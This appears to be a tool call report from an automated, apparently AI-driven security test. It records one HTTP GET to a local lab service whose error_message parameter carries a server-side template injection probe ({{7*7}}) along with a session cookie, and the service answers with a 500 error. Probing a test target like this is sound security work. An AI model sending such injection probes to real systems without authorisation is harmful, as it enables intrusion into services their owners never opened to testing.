# Tool Call Report: do_http_request

## Basic Info

- **Tool**: do_http_request
- **Task**: 1-2-1
- **Identifier**: error_empty_type_ssti_probe
- **Call ID**: 3Iex7JOqC4F4K7u57L4BlJ8ZKWI

## Parameters

### Raw AI Response

(not available - preset params mode)

### Parsed Parameters (YAML)

``````````yaml
headers: 'Cookie: session=eyJ1c2VyX2lkIjoxfQ.apTTVA.HHBk81jbuuBiaS770WPsS9OXIhs'
https: auto
method: GET
query-params: error_type=&error_message={{7*7}}
redirect-times: 0
show-request: "no"
timeout: 10
url: http://127.0.0.1:32792/error
``````````

## Execution Result

(empty)

## STDOUT

``````````
[info] mode: URL (GET http://127.0.0.1:32792/error)
[info] request packet (290 bytes):
GET /error?error_type=&error_message=%7B%7B7%2A7%7D%7D HTTP/1.1
Host: 127.0.0.1:32792
User-Agent: Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/83.0.4103.116 Safari/537.36
Cookie: session=eyJ1c2VyX2lkIjoxfQ.apTTVA.HHBk81jbuuBiaS770WPsS9OXIhs


[info] remote 127.0.0.1:32792 is open
[info] dns: 256ns, connect: 192.898µs, server: 7.767383ms, total: 8.754492ms
[info] response: HTTP/1.1 500 INTERNAL SERVER ERROR (body size: 265)
[info] response packet [size:516] saved to /home/djx/yakit-projects/temp/http-response-470014400.txt
[info] response packet (516 bytes):
HTTP/1.1 500 INTERNAL SERVER ERROR
Date: Thu, 03 Dec 2026 01:11:06 GMT
Server: Apache/2.4.67 (Debian)
Cache-Control: public, max-age=0
Pragma: no-cache
Expires: 0
Connection: close
Content-Type: text/html; charset=utf-8
Content-Length: 265

<!doctype html>
<html lang=en>
<title>500 Internal Server Error</title>
<h1>Internal Server Error</h1>
<p>The server encountered an internal error and was unable to complete your request. Either the server is overloaded or there is an error in the application.</p>

``````````

## STDERR

(empty)
